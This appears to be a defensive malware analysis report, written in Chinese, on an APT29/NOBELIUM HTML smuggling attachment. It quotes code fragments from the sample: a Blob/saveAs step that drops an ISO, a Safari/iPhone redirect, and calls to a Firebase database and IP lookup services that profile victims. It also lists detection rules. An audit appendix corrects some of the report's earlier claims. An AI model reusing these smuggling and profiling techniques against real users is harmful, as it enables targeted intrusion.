---
title: "俄 SVR APT29 / NOBELIUM 1.66MB MotW 绕过 HTML 走私页（saved from url=localhost + Firebase RTDB + iPhone 分流实样）"
type: sample_analysis
track: APT攻击
platform: Web
family: "APT29 (NOBELIUM)"
sha256: dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25
first_seen: "2024-12-05"
source_pool: live_malwarebazaar
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] APT29（Midnight Blizzard）假欧洲外交酒会邀请与WineLoader侧载.md"
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\dcf48223af8bb423\\dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25.html"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25.zip"
attack_surface: ["HTML-smuggling-ISO-delivery", "Firebase-RTDB-telemetry", "browser-fingerprint-profiling"]
coercion_mechanisms: ["fake-email-attachment-lure", "cross-OS-device-routing"]
evasion_techniques: ["saved-from-url-localhost-comment", "at-sign-padded-payload-obfuscation", "legitimate-cloud-C2-via-firebase", "Safari-iPhone-decoy-redirect"]
solvable_layers: ["SG", "page-tagger", "3B-Agent"]
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] APT29（Midnight Blizzard）假欧洲外交酒会邀请与WineLoader侧载.md"
deception_subtype: rat_loader_dropper
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# 俄 SVR APT29 / NOBELIUM 1.66MB MotW 绕过 HTML 走私页（saved from url=localhost + Firebase RTDB + iPhone 分流实样）

> **实测定位**：Wave 41 真实在野/权威归档样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25` |
| **原始交付文件名 / 归档** | `ceb859610faa19dc898a4d2351e28c84.html` |
| **归属家族 / 赛道** | `APT29 (NOBELIUM)` / **APT攻击**（`Web`） |
| **首次捕获 / 归档日期** | `2024-12-05`（来源：`live_malwarebazaar`） |
| **实测样本大小** | `1,665,453` 字节 |
| **本地落盘路径（永久留存）** | [dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25.html](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/dcf48223af8bb423/dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25.html) |
| **本地归档路径** | [dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25.zip) |
| **父级事件档案** | [[[APT] APT29（Midnight Blizzard）假欧洲外交酒会邀请与WineLoader侧载]] |

## 2. 核心发现摘要

2024-12-05 捕获的 **`APT29 / NOBELIUM`** 1.66 MB 高级多端自适应 HTML Smuggling 样本（`dcf48223`，标题 `dppy/attach.html`）。该样本一次性集成四项顶级 APT 前端工程技巧：（1）头部嵌入 **`<!-- saved from url=(0016)http://localhost -->`** 利用 IE/Edge 本地安全区域注释绕过 Mark-of-the-Web 限制；（2）通过 `api[.]ipify[.]org` 与 `ipinfo[.]io/json` 精准画像受害者出口 IP 与机构 ASN；（3）将受害者指纹实时写入 **Google Firebase Realtime Database（`security-updater-default-rtdb[.]firebaseio[.]com/root[.]json`）** 规避传统 C2 域名封堵；（4）尾部精准按设备分流——检测到 **`Safari` 或 `iPhone`** 立即跳转移动端专属链接 **`hxxps://supportcdn[.]web[.]app/c/drsuna`**，Windows 桌面端则在本地 1.66 MB 数据中直接解码走私载荷！

## 3. 逆向与静态结构实证

- MotW 注释绕过 + Firebase 无服务器遥测：显式包含 `<!-- saved from url=(0016)hxxp://localhost -->`、`hxxps://security-updater-default-rtdb[.]firebaseio[.]com/root[.]json`、`api[.]ipify[.]org` 与 `ipinfo[.]io/json`。
- 桌面/移动双端精准分流：`if (pl.indexOf("Safari")!=-1 || pl.indexOf("iPhone")!=-1) { location.href = "hxxps://supportcdn[.]web[.]app/c/drsuna"; }`，确保外交官无论是用办公 PC 还是私人 iPhone 打开附件均能命中定制攻击链。

## 4. 完整诱导与攻击链还原

投递 1.66 MB 离线 `.html` 附件 -> 本地打开触发 `getClient()` 经 `ipinfo`/`ipify` 采集身份并上报 Firebase RTDB -> 若为 iPhone/Safari 立即重定向至 `supportcdn[.]web[.]app` 移动端钓鱼/载荷页，若为 Windows 则触发本地 HTML Smuggling 释放载荷。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `page-tagger`, `3B-Agent`
- **攻击面标签**：`Web-APT-HTML-Smuggling`, `Web-Firebase-C2-Exfil`, `Web-CrossOS-Device-Routing`
- **诱导心理机制**：`diplomatic-attachment-html-smuggling`
- **对抗逃逸特征**：`motw-localhost-comment-bypass`, `firebase-realtime-db-telemetry`, `safari-iphone-secondary-redirect`, `1.66mb-embedded-payload-smuggling`
- **分层落地判定**：`SG` 针对 `>500 KB` 空 `<body>` HTML 含 `saved from url=(0016)http://localhost` + `firebaseio.com/*.json` + `ActiveXObject` 直接判为高级 APT Smuggling；`page-tagger` 与 `3B-Agent` 在浏览器打开本地大体积空白 HTML 并发起多探针外联与跨端跳转时实时阻断。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, page-tagger, 3B-Agent` — 页面为明文 HTML，顶层 JS 直接暴露 Blob 构造、application/x-cd-image 类型、saveAs 落盘与跨 OS 设备重定向，SG 静态规则可在不依赖不透明二进制的前提下命中投递链特征。
- **落盘二进制精确校验**：`SHA-256 = dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/dcf48223af8bb423/dcf48223af8bb423a0b6d4a366163b9308e9102764f0e188318a53f18d6abd25.html)

**实证复核摘要**：该样本为一份 1,665,453 字节的明文 HTML 投递页（哈希 dcf48223… 已字节级校验），标题为 `dppy/attach.html`，属典型的 HTML Smuggling 投递载体。字节级可验证的行为仅有：以 `application/x-cd-image` 类型构造 Blob 并 `saveAs` 落盘为 `dppy/empty[.]iso`，通过 Safari/iPhone UA 分支把移动端重定向至 `hxxps://supportcdn[.]web[.]app/c/drsuna`，并外联 ipify、ipinfo 与 Firebase RTDB 三个端点做画像/遥测。页面不含任何密码输入元素，故其诱骗类别应归为静默投递器而非密码框诱导。诚实边界在于：主体载荷以 `@` 填充的自定义编码块存放于 HTML 内部，本轮未解出 ISO 内层文件（如 LNK/脚本），因此实际执行链仅到"载体 ISO 落盘"这一层，原报告对其后行为与 MotW 绕过有效性的描述均属推断而非字节实证。

**本地磁盘实测证据锚点**：
- 文件 SHA-256 `dcf48223…abd25` 与磁盘落盘一致，大小 1,665,453 字节，magic `0a3c21444f435459`（即 `\n<!DOCTYPE`），text_head 实测含 `<!-- saved from url=(0016)hxxp://localhost -->` 及 `X-UA-Compatible: IE=11`。
- text_tail 实测 `blob = new Blob([bA], {type: "application/x-cd-image"}); saveAs(blob, "dppy/empty[.]iso");`，并以 `pl[.]indexOf("Safari")!=-1 || pl[.]indexOf("iPhone")!=-1` 判定后执行 `location[.]href = "hxxps://supportcdn[.]web[.]app/c/drsuna"`。
- 实测外联端点仅四个：`hxxps://api[.]ipify[.]org?format=json`、`hxxps://ipinfo[.]io/json`、`hxxps://security-updater-default-rtdb[.]firebaseio[.]com/root[.]json`、`hxxps://supportcdn[.]web[.]app/c/drsuna`；`has_pwd_input: false`，全程无任何密码输入框或伪造登录模态。

**自查纠偏记录（较旧版报告修正项）**：
- 样本元信息文件名标注为 "166MB"，实测磁盘字节为 1,665,453（约 1.66 MB），存在百倍量级笔误。
- 原报告称桌面端"在本地 1.66 MB 数据中直接解码走私载荷"，实测尾部为 `blob = new Blob([bA], {type: "application/x-cd-image"}); saveAs(blob, "dppy/empty[.]iso");`，即直接落盘载体 ISO，原报告未体现这一关键落盘事实。
- 原报告将 `<!-- saved from url=(0016)hxxp://localhost -->` 定性为 MotW 绕过，实测该字节仅为 IE 时代的区域来源标记注释，现代 Edge/Chrome 已不据此调整区域判定，机制定性偏夸大。
- text_head 中 `awpng` 变量为大段 `@` 字符填充的自定义编码块，原报告未给出解码算法，ISO 内部载荷（如 LNK/脚本）未做字节级解包验证。
<!-- CLAUDE_AUDIT_END -->
